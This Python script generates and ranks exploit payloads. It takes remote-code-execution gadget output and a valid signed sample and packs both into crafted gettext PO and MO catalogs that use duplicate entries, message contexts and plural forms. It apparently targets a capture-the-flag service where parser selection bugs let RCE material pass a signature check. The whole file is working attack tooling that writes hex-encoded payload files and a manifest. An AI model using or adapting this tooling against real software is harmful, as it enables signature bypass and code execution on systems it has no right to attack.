#!/usr/bin/env python3
"""Build a compact queue for gettext PO/MO inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-gettext-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def po_escape(value: bytes) -> str:
    text = value.decode("ascii")
    return text.replace("\\", "\\\\").replace('"', '\\"')


def po_string(value: bytes, mode: str) -> bytes:
    text = po_escape(value)
    if mode == "multiline":
        chunks = [text[i : i + 48] for i in range(0, len(text), 48)]
        return ('""\n' + "\n".join(f'"{chunk}"' for chunk in chunks)).encode("ascii")
    return f'"{text}"'.encode("ascii")


def po_entry(msgid: bytes, msgstr: bytes, mode: str, ctx: bytes | None = None, comments: list[bytes] | None = None) -> bytes:
    lines: list[bytes] = []
    for comment in comments or []:
        lines.append(comment)
    if ctx is not None:
        lines.append(b"msgctxt " + po_string(ctx, mode))
    lines.append(b"msgid " + po_string(msgid, mode))
    lines.append(b"msgstr " + po_string(msgstr, mode))
    return b"\n".join(lines) + b"\n"


def po_plural(msgid: bytes, valid_value: bytes, rce_value: bytes, mode: str, ctx: bytes | None = None) -> bytes:
    lines: list[bytes] = [b"#. active-index=1"]
    if ctx is not None:
        lines.append(b"msgctxt " + po_string(ctx, mode))
    lines.extend(
        [
            b"msgid " + po_string(msgid, mode),
            b"msgid_plural " + po_string(msgid + b"_plural", mode),
            b"msgstr[0] " + po_string(valid_value, mode),
            b"msgstr[1] " + po_string(rce_value, mode),
        ]
    )
    return b"\n".join(lines) + b"\n"


def po_header(active: bytes = b"next") -> bytes:
    return (
        b'msgid ""\n'
        b'msgstr ""\n'
        b'"Project-Id-Version: cucumber-farm\\n"\n'
        b'"Content-Type: text/plain; charset=UTF-8\\n"\n'
        b'"X-Active-Context: '
        + active
        + b'\\n"\n'
        b'"X-Active-Index: 1\\n"\n'
    )


def po_catalog(entries: list[bytes], active: bytes = b"next") -> bytes:
    return po_header(active) + b"\n" + b"\n".join(entries)


def make_mo(entries: list[tuple[bytes, bytes]]) -> bytes:
    # GNU MO, little-endian. Keep duplicate originals in table order so parsers
    # that iterate into a dict can expose first-vs-last selection differences.
    ids = b""
    strs = b""
    id_meta: list[tuple[int, int]] = []
    str_meta: list[tuple[int, int]] = []
    for msgid, msgstr in entries:
        id_meta.append((len(msgid), len(ids)))
        ids += msgid + b"\x00"
        str_meta.append((len(msgstr), len(strs)))
        strs += msgstr + b"\x00"

    n = len(entries)
    keystart = 7 * 4
    valuestart = keystart + n * 8
    idstart = valuestart + n * 8
    strstart = idstart + len(ids)
    out = bytearray()
    out += struct.pack("<Iiiiiii", 0x950412DE, 0, n, keystart, valuestart, 0, 0)
    for length, offset in id_meta:
        out += struct.pack("<II", length, idstart + offset)
    for length, offset in str_meta:
        out += struct.pack("<II", length, strstart + offset)
    out += ids
    out += strs
    return bytes(out)


def field_values(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes, fieldset: str) -> tuple[bytes, bytes, bytes, bytes]:
    if fieldset == "save_digest":
        return b"save", b"digest", valid_b64, rce_b64
    if fieldset == "payload_sig":
        return b"payload", b"sig", valid_b64, rce_b64
    if fieldset == "data_hash":
        return b"data", b"hash", valid_b64, rce_b64
    raise ValueError(fieldset)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    catalog_kind = str(rec.get("catalog_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "context_next" in pattern or "plural_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "context_current" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if catalog_kind == "mo":
        value += 14
    if value_mode == "multiline":
        value += 6
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"catalog_kind:{rec.get('catalog_kind')}",
        f"catalog_shape:{rec.get('catalog_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    modes = ["single", "multiline"]
    fieldsets = ["save_digest", "payload_sig", "data_hash"]

    for mode in modes:
        for fieldset in fieldsets:
            payload_key, digest_key, valid_payload, rce_payload = field_values(valid_b64, valid_digest, rce_b64, fieldset)
            valid_entries = [po_entry(payload_key, valid_payload, mode), po_entry(digest_key, valid_digest, mode)]
            rce_entries = [po_entry(payload_key, rce_payload, mode), po_entry(digest_key, valid_digest, mode)]
            rows.extend(
                [
                    ("po_duplicate_msgid_valid_then_rce", fieldset, mode, "po", "duplicate", po_catalog([*valid_entries, *rce_entries])),
                    ("po_duplicate_msgid_rce_then_valid", fieldset, mode, "po", "duplicate", po_catalog([*rce_entries, *valid_entries], b"current")),
                    (
                        "po_context_next",
                        fieldset,
                        mode,
                        "po",
                        "context",
                        po_catalog(
                            [
                                po_entry(payload_key, valid_payload, mode, b"current"),
                                po_entry(digest_key, valid_digest, mode, b"current"),
                                po_entry(payload_key, rce_payload, mode, b"next"),
                                po_entry(digest_key, valid_digest, mode, b"next"),
                            ]
                        ),
                    ),
                    (
                        "po_plural_one",
                        fieldset,
                        mode,
                        "po",
                        "plural",
                        po_catalog([po_plural(payload_key, valid_payload, rce_payload, mode), po_entry(digest_key, valid_digest, mode)]),
                    ),
                ]
            )

            mo_common = [
                (b"", b"Project-Id-Version: cucumber-farm\nX-Active-Context: next\nX-Active-Index: 1\n"),
                (digest_key, valid_digest),
            ]
            rows.extend(
                [
                    ("mo_duplicate_original_valid_then_rce", fieldset, mode, "mo", "duplicate", make_mo([(payload_key, valid_payload), (payload_key, rce_payload), *mo_common])),
                    ("mo_duplicate_original_rce_then_valid", fieldset, mode, "mo", "duplicate", make_mo([(payload_key, rce_payload), (payload_key, valid_payload), *mo_common])),
                    (
                        "mo_context_next",
                        fieldset,
                        mode,
                        "mo",
                        "context",
                        make_mo([(b"current\x04" + payload_key, valid_payload), (b"current\x04" + digest_key, valid_digest), (b"next\x04" + payload_key, rce_payload), (b"next\x04" + digest_key, valid_digest), *mo_common]),
                    ),
                    (
                        "mo_plural_one",
                        fieldset,
                        mode,
                        "mo",
                        "plural",
                        make_mo([(payload_key + b"\x00" + payload_key + b"_plural", valid_payload + b"\x00" + rce_payload), *mo_common]),
                    ),
                ]
            )

        rows.extend(
            [
                ("po_full_inner_duplicate_valid_then_rce", "inner", mode, "po", "duplicate", po_catalog([po_entry(b"inner", valid_inner, mode), po_entry(b"inner", rce_inner, mode)])),
                (
                    "po_full_inner_context_next",
                    "inner",
                    mode,
                    "po",
                    "context",
                    po_catalog([po_entry(b"inner", valid_inner, mode, b"current"), po_entry(b"inner", rce_inner, mode, b"next")]),
                ),
                ("mo_full_inner_duplicate_valid_then_rce", "inner", mode, "mo", "duplicate", make_mo([(b"inner", valid_inner), (b"inner", rce_inner), (b"", b"X-Active-Context: next\n")])),
                (
                    "mo_full_inner_context_next",
                    "inner",
                    mode,
                    "mo",
                    "context",
                    make_mo([(b"current\x04inner", valid_inner), (b"next\x04inner", rce_inner), (b"", b"X-Active-Context: next\n")]),
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, catalog_kind, catalog_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_gettext_{pattern_name}_{fieldset}_{value_mode}_{catalog_kind}_{catalog_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_gettext",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "catalog_kind": catalog_kind,
                    "catalog_shape": catalog_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in gettext PO/MO catalogs to target catalog parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_gettext_rank"] = idx
        rec["inner_gettext_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "catalog_kinds": {}, "catalog_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("catalog_kinds", str(rec.get("catalog_kind"))),
            ("catalog_shapes", str(rec.get("catalog_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
